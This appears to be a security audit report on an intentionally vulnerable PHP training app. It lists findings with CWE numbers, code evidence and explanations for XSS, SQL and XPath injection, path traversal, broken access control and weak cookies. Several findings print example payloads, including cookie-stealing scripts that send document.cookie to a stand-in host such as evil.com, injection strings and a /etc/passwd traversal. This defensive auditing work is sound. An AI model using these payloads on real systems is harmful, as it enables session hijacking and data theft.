
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are attacker-controlled values interpolated directly into an HTML string that is appended to the page content without any HTML-encoding (`htmlspecialchars`). An attacker can submit e.g. `resource` = `<script>document.location='https://evil.com/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) to execute arbitrary JavaScript in the context of the application session, enabling session hijacking, credential theft, or actions on behalf of the victim. Note that `$userRoleTitle` is also attacker-influenced indirectly, but the direct POST values are sufficient for exploitation.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (business-layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {
        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }
        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only restriction enforced server-side is that a user cannot delete themselves. The "Delete" button is hidden in the UI for non-admin roles, but the action handler never verifies that the logged-in user has the `admin` role before calling `deleteUser()`. Any authenticated user (e.g., an `employee`) can submit a forged POST with `action=Delete` and an arbitrary `user` id to delete any account in the system. This is the core broken-access-control flaw the lesson models, and it is a real exploitable weakness in the code as written.

### [HIGH] Insecure direct object reference / unauthorized data exposure in View action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
...
$userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` renders sensitive details (salary, credit card number, credit limit, address, phone) for whatever `user` id is supplied in the POST, without verifying the requester is authorized to view that record. An `employee` (whose UI only lists themselves) can tamper the `user` parameter to enumerate and view any other user's PII and financial data.

### [MEDIUM] Plaintext password storage and comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265, 301, 305-322`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
...
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are stored in plaintext in the database and compared directly in the SQL query. Any read of the table (e.g., via the IDOR above or a DB compromise) exposes all credentials. Passwords should be stored as salted hashes (e.g., `password_hash()`/`password_verify()`).

### [LOW] Hardcoded seed credentials including full credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305-322`
- **CWE**: CWE-798
- **Evidence**:
```
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
'New York, NY', '443-689-0192', '55000', '2578546969853547', '5000'),
```
- **Explanation**: The seed data hardcodes plaintext passwords and full credit card numbers (valid-looking PANs) in source control. Even for a training app, real-looking PANs and credentials in the repository are a concrete sensitive-data exposure.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path)
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: If an exception is thrown during credential validation (e.g., by omitting the `password` parameter entirely, causing an undefined-index/error, or otherwise forcing an error), the `deleteSessionData()` call on line 84 is skipped. Since the session data was already saved on line 76 (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])`), the subsequent check on line 99 finds a valid session and grants access as an authenticated user without any valid credentials. An attacker bypasses authentication by manipulating the presence/shape of request parameters to force an exception during the comparison.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in the source. Anyone with access to the codebase (or the deployed source) can authenticate with `webgoat`/`webgoat`.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced browsing to unprotected configuration page (broken access control)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425 (Direct Request / Forced Browsing)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The "configuration page" is served to any user whose request URL ends in `/conf`, with no authentication, authorization, or CSRF-token check. An attacker who guesses the URL (the lesson hints it is guessable) gains access to a page that allows resetting the admin password. Note: this is an intentionally vulnerable WebGoat lesson, so the weakness is by design; in a real application this would be HIGH/CRITICAL.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped username in response
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML output without `htmlspecialchars()` (or any escaping). An attacker can craft a form/auto-submitting page that posts `username=<script>document.location='https://evil.com/?c='+document.cookie</script>` along with `color=green`; when the victim views the response, the injected script executes in the context of the application, allowing session/cookie theft or page defacement. Note the payload is reflected even when the username doesn't match `admin`, since the message is only built on the success branch — so the attacker must also submit `color=green`, which is trivially guessable (as the lesson hints themselves note).

## challenges/single/HTTPOnly/index.php

### [LOW] Session-like cookie set without HTTPOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie in HTTPS Session Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which mimics a session identifier (`SESSION-123456678`), is explicitly set with the `httponly` flag set to `false`. An attacker who can inject any JavaScript into the page (e.g., via XSS elsewhere in the application) can read the cookie via `document.cookie` and steal the session value. Note: this appears to be an intentionally vulnerable training lesson (WebGoat-style), so the weakness is by design for educational purposes; in a production application this would be a real session-cookie exposure.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Reliance on Data Without Validation) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The price of the item is taken directly from a user-supplied POST parameter (transmitted via a hidden HTML form field) and used to compute the amount charged to the credit card. An attacker can intercept the request (e.g., with a proxy) and set `price` to any value, such as `1` or a negative number, purchasing items at an arbitrary price. Server-side price lookup from a trusted source is required; the server never validates that the submitted price matches the actual product price.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and then concatenated directly into the HTML response without any output encoding (`htmlspecialchars`). An attacker can submit `username=<script>document.location='https://evil.com/?c='+document.cookie</script>` (or `<img src=x onerror=...>`) to execute arbitrary JavaScript in the context of the application's origin, enabling session hijacking, credential theft, or defacement of the lesson page. The `str_replace("\n", "<br>", ...)` on line 71 only affects the newline case and does not sanitize HTML metacharacters.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` is passed unvalidated into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can inject arbitrary SQL (e.g. `101 OR 1=1`, or UNION/stacked queries depending on the DB layer) to dump or manipulate database contents. The reflected query at line 89 also echoes raw input, enabling reflected XSS in the alert box. While this is an intentionally vulnerable training lesson, the code as written is exploitable by any user who can reach the lesson endpoint.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal in file viewer
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` POST parameter is concatenated directly to the allowed directory with no canonicalization or allowlist check. An attacker can submit `file=../../../../etc/passwd` (or any path) to read arbitrary files readable by the web server user, e.g. application configs, `/etc/shadow` if permissions allow, or source code containing secrets. The lesson's own "completion" check (`strpos($fileName, "/")`) confirms traversal is possible rather than prevented.

### [MEDIUM] Reflected XSS via unsanitized file name output
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()`. A crafted POST such as `file=<script>document.location='//evil/?c='+document.cookie</script>` (which also passes `file_exists` if it contains a valid path suffix, or simply triggers the "File does not exists" branch is avoided by appending a real file) executes attacker JavaScript in the victim's browser, enabling session hijacking or defacement via a CSRF-style POST form auto-submitted from an attacker-controlled page.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
The content originates from attacker-controlled POST data at line 79:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The value of `$_POST['content']` is stored in the session and later echoed into the page without any HTML encoding (no `htmlspecialchars`/`htmlentities`). An attacker submits `<script>document.location='http://evil/?c='+document.cookie</script>` (optionally prefixed with text containing `?SID=` to pass the `strpos` check at line 76) as the "email content". The payload is persisted in the session and rendered raw whenever stage 2 is displayed, executing arbitrary JavaScript in the victim's browser — session hijacking, credential theft, or driving the victim through the lesson stages.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source and also disclosed in the hint text at line 67 (`Log in as Jane with user name jane and password tarzan`). Anyone with source access knows the valid credentials; if this pattern were reused in a real authentication context it would allow unauthorized access. (Likely intentional for the lesson, hence LOW.)

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt (`"12345"`), then "encoded" with a Caesar shift of +1 and a string reversal — both trivially reversible without any secret. An attacker who knows or guesses a username (e.g. `alice`, hardcoded at line 34) can forge a valid cookie offline: compute `strrev` of each character shifted by +1 of `"alice12345"`, set the `AuthCookie` cookie, and be authenticated as that user without credentials. Additionally, the salt is hardcoded in source (CWE-798), so the cookie value is fully predictable. Impact: complete authentication bypass / session forgery for any known username.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath expression without sanitization or parameterization. An attacker can submit a username like `' or '1'='1` (or `'] | /employees/employee[('` style payloads) to alter the query logic, bypass authentication, and dump all employee records (login IDs, account numbers, salaries). The lesson even treats multiple returned records as "success", demonstrating full data disclosure via injection.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped PIN in error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. Since the validation branch requires a non-numeric or non-3-length value, an attacker can submit e.g. `pin=<script>document.location='//evil.com/?c='+document.cookie</script>` and the payload is reflected verbatim into the page, executing arbitrary JavaScript in the victim's browser (session/cookie theft, defacement, credential capture). Even though `is_numeric` is checked, the check only determines which branch renders — the malicious value is echoed in the failure branch itself, so any non-numeric payload is reflected.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into the HTML page without `htmlspecialchars()` or any output encoding. An attacker can submit a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is then executed in the browser of every user who views the lesson page, enabling session hijacking, cookie theft, and defacement. This is a persistent (stored) XSS since the payload remains in the database until messages are deleted.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Cross-Site Scripting via unsanitized user message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` is passed to `addMessage()` without any sanitization or output encoding (no `htmlspecialchars()` or equivalent). The message is later rendered into the lesson's HTML content, so an attacker can inject arbitrary JavaScript (e.g., `<script>document.location='//evil.com/?c='+document.cookie</script>`), which executes in the browser of any user viewing the page — enabling session hijacking, cookie theft, or defacement. Even though the lesson is intentionally vulnerable (it is a WebGoat-style training exercise), the code as written performs no output encoding, and the completion check (`$_POST['success']`) is client-controlled, allowing lesson completion to be forged by simply POSTing `success=1`.
